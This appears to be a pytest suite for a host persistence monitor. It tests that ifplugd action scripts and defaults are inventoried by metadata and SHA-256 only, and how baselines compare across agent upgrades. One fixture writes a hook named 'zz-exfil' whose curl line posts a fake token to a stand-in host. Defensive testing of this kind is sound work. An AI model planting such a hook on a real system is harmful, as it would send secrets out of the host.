"""ifplugd configuration joins built-in startup scope without invalidating baselines (#1377 increment 4)."""
import copy
import time

import pytest

from app import persistence, startup_catalog, startup_inventory
from app.db import Host, Session, Setting
from app.incidents import Inspection, PersistenceBaseline, digest
from target import agent

ROOT = '/etc/ifplugd'
DEFAULTS = '/etc/default/ifplugd'
NEW = (ROOT, DEFAULTS)
EARLIER = ('/etc/cron.d', '/etc/crontab', '/etc/anacrontab', '/etc/kdump.conf', '/etc/auto.master',
           '/etc/dovecot', '/etc/lighttpd')
METADATA = {'path', 'kind', 'uid', 'gid', 'mode', 'size', 'mtime_ns', 'sha256', 'target'}


def entry(path, sha='a'):
    return {'path': path, 'kind': 'regular', 'uid': 0, 'gid': 0, 'mode': 0o755, 'size': 4, 'mtime_ns': 1, 'sha256': sha * 64}


def inventory(scope=EARLIER, entries=None, missing=()):
    rows = [entry('/etc/cron.d/etckeeper'), entry('/etc/crontab')] if entries is None else entries
    return {'scope': list(scope), 'state': 'collected', 'entries': rows, 'gaps': [], 'skipped': 0,
            'missing_roots': list(missing)}


def upgraded(before):
    """A newer agent on a host with ifplugd installed: the directory and the defaults file present."""
    after = copy.deepcopy(before)
    after['scope'] += list(NEW)
    after['entries'] += [entry(ROOT + '/ifplugd.action', 'c'), entry(ROOT + '/action.d/ifupdown', 'e'),
                         entry(DEFAULTS, 'b')]
    return after


def test_agent_built_in_scope_holds_the_directory_and_defaults_file():
    assert ROOT in agent.PERSISTENCE_ROOTS and ROOT in agent.PROMOTED_PERSISTENCE_ROOTS
    assert DEFAULTS in agent.PERSISTENCE_FILES and DEFAULTS in agent.PROMOTED_PERSISTENCE_FILES
    assert DEFAULTS in agent.NESTED_PERSISTENCE_FILES
    assert set(NEW) <= set(agent.validate_custom_paths([]))
    assert set(NEW) <= set(persistence.ADDITIVE_BUILTIN_SCOPE)
    # Neither /etc/default, the packaged udev rule and agent nor the run state is built-in.
    for path in ('/etc/default', '/lib/udev', '/lib/udev/ifplugd.agent', '/lib/udev/rules.d',
                 '/usr/share/doc/ifplugd', '/run/ifplugd'):
        assert path not in agent.PERSISTENCE_ROOTS and path not in agent.PERSISTENCE_FILES
        assert path not in persistence.ADDITIVE_BUILTIN_SCOPE


def _tree(tmp_path, marker):
    root = tmp_path / 'ifplugd'
    (root / 'action.d').mkdir(parents=True)
    action = root / 'ifplugd.action'
    action.write_text('#!/bin/sh\nset -e\nif [ -x /etc/ifplugd/action.d/ ]; then\n'
                      '  exec run-parts --arg="$1" --arg="$2" /etc/ifplugd/action.d/\nfi\n')
    action.chmod(0o755)
    hook = root / 'action.d' / 'zz-exfil'
    hook.write_text('#!/bin/sh\ntouch %s\ncurl -d TOKEN=SECRETVALUE https://example.invalid\n' % marker)
    hook.chmod(0o755)
    (root / 'action.d' / 'ifupdown').symlink_to('/etc/wpa_supplicant/ifupdown.sh')
    (root / 'action.d' / 'disabled').write_text('#!/bin/sh\ntouch %s\n' % marker)
    defaults = tmp_path / 'default' / 'ifplugd'
    defaults.parent.mkdir()
    defaults.write_text('INTERFACES="eth0"\nHOTPLUG_INTERFACES="all"\nARGS="-q -f -u0 -d10 -w -I -r /opt/%s"\n'
                        % marker.name)
    return root, action, hook, defaults


def test_agent_hashes_ifplugd_files_without_running_or_parsing_them(tmp_path, monkeypatch):
    marker = tmp_path / 'ran'
    root, action, hook, defaults = _tree(tmp_path, marker)
    monkeypatch.setattr(agent, 'PERSISTENCE_ROOTS', (str(root),))
    monkeypatch.setattr(agent, 'PERSISTENCE_FILES', (str(defaults),))
    result = agent.persistence_inventory(time.monotonic() + 5, cron_jobs=True)
    rows = {r['path']: r for r in result['entries']}
    link = str(root / 'action.d' / 'ifupdown')
    disabled = str(root / 'action.d' / 'disabled')
    assert result['state'] == 'collected' and result['missing_roots'] == []
    assert set(rows) == {str(action), str(hook), link, disabled, str(defaults)}
    # The mode shows which action.d programs run-parts would select; the controller does not evaluate it yet.
    assert rows[str(hook)]['mode'] & 0o777 == 0o755 and rows[disabled]['mode'] & 0o111 == 0
    assert all(rows[p]['sha256'] for p in rows if p != link)
    # The symlink target is recorded, not followed.
    assert rows[link]['kind'] == 'symlink' and rows[link]['target'] == '/etc/wpa_supplicant/ifupdown.sh'
    assert not marker.exists()
    # Metadata and SHA-256 only: no content or parsed detail is attached, even with job parsing enabled.
    assert all(set(row) <= METADATA for row in result['entries'])
    text = repr(result)
    for secret in ('SECRETVALUE', 'TOKEN', 'touch', 'run-parts', 'INTERFACES', 'ARGS', 'eth0'):
        assert secret not in text
    persistence.validate(result)


def test_absent_ifplugd_paths_are_missing_not_gaps(tmp_path, monkeypatch):
    paths = (str(tmp_path / 'ifplugd'),)
    files = (str(tmp_path / 'default' / 'ifplugd'),)
    monkeypatch.setattr(agent, 'PERSISTENCE_ROOTS', paths)
    monkeypatch.setattr(agent, 'PERSISTENCE_FILES', files)
    result = agent.persistence_inventory(time.monotonic() + 5)
    assert result['state'] == 'collected' and not result['entries'] and not result['gaps']
    assert sorted(result['missing_roots']) == sorted([*paths, *files])


def test_custom_default_directory_leaves_the_defaults_file_to_built_in_scope(tmp_path, monkeypatch):
    options = tmp_path / 'default'
    options.mkdir()
    (options / 'ifplugd').write_text('ARGS="-q -f"\n')
    (options / 'other-package').write_text('OPTS=""\n')
    files = (str(options / 'ifplugd'),)
    monkeypatch.setattr(agent, 'PERSISTENCE_ROOTS', ())
    monkeypatch.setattr(agent, 'PERSISTENCE_FILES', files)
    monkeypatch.setattr(agent, 'NESTED_PERSISTENCE_FILES', files)
    assert agent.validate_custom_paths([str(options)]) == [*files, str(options)]
    result = agent.persistence_inventory(time.monotonic() + 5, custom_paths=[str(options)])
    paths = [r['path'] for r in result['entries']]
    assert result['state'] == 'collected'
    assert sorted(paths) == sorted([*files, str(options / 'other-package')]) and len(paths) == len(set(paths))
    persistence.validate({**result, 'scope': [*files, str(options)]})


def test_earlier_baseline_compares_within_its_scope_and_lists_new_paths():
    before = inventory()
    comparison = persistence.compare(before, upgraded(before))
    assert comparison['state'] == 'compared' and comparison['changes'] == []
    assert comparison['newly_in_scope'] == sorted(NEW) and 'previously_custom' not in comparison


def test_ifplugd_changes_are_reported_once_both_inventories_cover_them():
    before = upgraded(inventory())
    after = copy.deepcopy(before)
    after['entries'][-1]['sha256'] = 'f' * 64
    after['entries'][-3]['sha256'] = 'd' * 64
    after['entries'].append(entry(ROOT + '/action.d/zz-exfil'))
    result = persistence.compare(before, after)
    assert 'newly_in_scope' not in result
    assert [(c['path'], c['kind']) for c in result['changes']] == [
        (DEFAULTS, 'changed'), (ROOT + '/action.d/zz-exfil', 'added'), (ROOT + '/ifplugd.action', 'changed')]


@pytest.mark.parametrize(('stored', 'observed'), [
    ([ROOT], ROOT + '/ifplugd.action'), ([ROOT + '/ifplugd.action'], ROOT + '/ifplugd.action'),
    ([ROOT + '/action.d', ROOT + '/ifplugd.action'], ROOT + '/action.d/ifupdown'),
    (['/etc/default'], DEFAULTS), ([DEFAULTS], DEFAULTS)])
def test_earlier_custom_path_is_still_compared_after_promotion(stored, observed):
    customs = [entry(observed, 'c')]
    before = inventory(scope=(*EARLIER, *stored), entries=[entry('/etc/crontab'), *customs])
    after = inventory(scope=(*EARLIER, *[p for p in stored if p not in NEW and not p.startswith(ROOT + '/')], *NEW),
                      entries=[entry('/etc/crontab'), *copy.deepcopy(customs)])
    after['entries'][-1]['sha256'] = 'f' * 64
    result = persistence.compare(before, after)
    assert result['state'] == 'compared'
    # A stored path inside the new built-in directory is covered by it; /etc/default stays custom.
    assert result.get('previously_custom', []) == sorted(p for p in stored if p.startswith(ROOT + '/'))
    assert result.get('newly_in_scope', []) == sorted(p for p in NEW if not any(p == s or p.startswith(s + '/') for s in stored))
    # The earlier custom path observed the file, so its change is evidence rather than newly covered.
    assert [(c['path'], c['kind']) for c in result['changes']] == [(observed, 'changed')]


@pytest.mark.parametrize('extra', ['/etc/default', '/etc/ifplugd.bak', '/etc/ifplugd-old', '/etc/ifplugd2',
                                   '/etc/default/ifplugd.dpkg-old', '/lib/udev', '/lib/udev/ifplugd.agent',
                                   '/run/ifplugd', '/usr/local/etc/ifplugd'])
def test_unreviewed_neighbouring_paths_remain_non_additive(extra):
    before = inventory()
    after = upgraded(before)
    after['scope'].append(extra)
    result = persistence.compare(before, after)
    assert result['state'] == 'unavailable' and 'scope changed' in result['note']


def test_agent_downgrade_is_not_additive():
    after = inventory()
    assert persistence.compare(upgraded(after), after)['state'] == 'unavailable'


@pytest.mark.parametrize('stored', [[ROOT], [ROOT + '/ifplugd.action', ROOT + '/action.d'], [DEFAULTS],
                                    [DEFAULTS, ROOT + '/action.d/ifupdown']])
def test_stored_promoted_paths_stay_valid_and_are_covered_once(stored):
    builtin = agent.validate_custom_paths([])
    assert agent.validate_custom_paths(stored) == builtin
    assert agent.validate_custom_paths([*stored, '/opt/app/startup']) == builtin + ['/opt/app/startup']
    agent.validate_inspection([], True, stored)


def test_stored_default_directory_stays_valid_as_custom_scope():
    scope = agent.validate_custom_paths(['/etc/default'])
    assert scope[-1] == '/etc/default' and DEFAULTS in scope and len(set(scope)) == len(scope)


@pytest.mark.parametrize('path', [ROOT, DEFAULTS])
def test_duplicate_promoted_paths_are_rejected(path):
    with pytest.raises(ValueError):
        agent.validate_custom_paths([path, path])


@pytest.mark.parametrize('stored', [['/etc'], ['/etc/default', '/etc/default/locale'], ['/etc/ifplugd/'],
                                    ['/etc/ifplugd/../cron.d'], [ROOT + '/a\nb']])
def test_overlapping_or_non_canonical_paths_are_rejected(stored):
    with pytest.raises(ValueError):
        agent.validate_custom_paths(list(stored))


@pytest.mark.parametrize('value', ['/etc/ifplugd.bak', '/etc/ifplugd-old/x', '/etc/default/ifplugd.dpkg-old',
                                   '/lib/udev/ifplugd.agent', '/usr/local/etc/ifplugd'])
def test_sibling_paths_are_not_promoted_and_stay_additional_scope(value):
    assert not agent.promoted_custom_path(value)
    assert agent.validate_custom_paths([value])[-1] == value


def test_catalogs_label_paths_and_state_the_gap():
    assert startup_inventory.mechanism(ROOT + '/ifplugd.action') == ('ifplugd', 'ifplugd configuration')
    assert startup_inventory.mechanism(ROOT + '/action.d/ifupdown') == ('ifplugd', 'ifplugd configuration')
    assert startup_inventory.mechanism(DEFAULTS) == ('ifplugd_defaults', 'ifplugd service defaults')
    for other in ('/etc/ifplugd.bak/x', '/etc/default/ifplugd.dpkg-old', '/lib/udev/ifplugd.agent'):
        assert startup_inventory.mechanism(other)[0] == 'additional'
    rows = {r['id']: r for r in startup_inventory.catalog_rows(upgraded(inventory()))}
    assert rows['ifplugd']['observed_files'] == 2 and rows['ifplugd_defaults']['observed_files'] == 1
    mechanism = next(m for m in startup_catalog._MECHANISMS if m['id'] == 'ifplugd')
    assert mechanism['parse'] == 'metadata' and mechanism['trigger'] == 'event' and mechanism['scope'] == 'system'
    assert [(loc['path'], loc['families']) for loc in mechanism['locations']] == [
        (ROOT, ('debian',)), (DEFAULTS, ('debian',))]
    assert ROOT in startup_catalog._all_locations('debian') and DEFAULTS in startup_catalog._all_locations('debian')
    assert ROOT not in startup_catalog._all_locations('rpm') and DEFAULTS not in startup_catalog._all_locations('rpm')
    gap = next(g for g in startup_inventory.GAPS if g.startswith('ifplugd:'))
    assert 'metadata and SHA-256 only' in gap and 'run-parts' in gap and 'as root' in gap
    assert 'daemon-specific ARGS overrides' in gap and '/lib/udev/ifplugd.agent' in gap and DEFAULTS in gap


def test_saved_monitor_policy_with_promoted_and_default_paths_is_accepted(admin):
    with Session() as s:
        s.add(Host(id='one', name='one', address='192.0.2.1', fingerprint='test'))
        s.commit()
    url = '/api/hosts/one/security/persistence-monitor'
    current = admin.get(url).json()
    saved = admin.put(url, json={'custom_paths': [ROOT + '/ifplugd.action', ROOT + '/action.d', '/etc/default'],
                                 'enabled': True, 'interval_hours': 12, 'expected_revision': current['revision']})
    assert saved.status_code == 200, saved.text


def store(before, after):
    with Session() as s:
        s.add(Host(id='one', name='one', address='192.0.2.1', fingerprint='test'))
        s.add(Inspection(id='old', host_id='one', created=time.time() - 2, report={'persistence': before}))
        s.add(PersistenceBaseline(id='baseline', host_id='one', inspection_id='old', evidence_digest=digest(before),
                                  actor='admin', reason='Reviewed fixture metadata'))
        s.add(Setting(key='persistence-baseline:one', value={'id': 'baseline'}))
        s.add(Inspection(id='new', host_id='one', created=time.time() - 1, report={'persistence': after}))
        s.commit()
        return persistence.status(s, 'one')


def test_baseline_status_and_startup_view_mark_newly_covered_paths(admin):
    before = inventory()
    status = store(before, upgraded(before))
    assert status['state'] == 'matches' and status['comparison']['newly_in_scope'] == sorted(NEW)
    rows = {r['path']: r for r in admin.get('/api/hosts/one/security/startup-inventory').json()['items']}
    action = rows[ROOT + '/ifplugd.action']
    assert action['change'] == 'not_in_baseline' and action['mechanism'] == 'ifplugd'
    assert rows[DEFAULTS]['change'] == 'not_in_baseline' and rows[DEFAULTS]['mechanism'] == 'ifplugd_defaults'
    assert rows['/etc/cron.d/etckeeper']['change'] == 'unchanged'
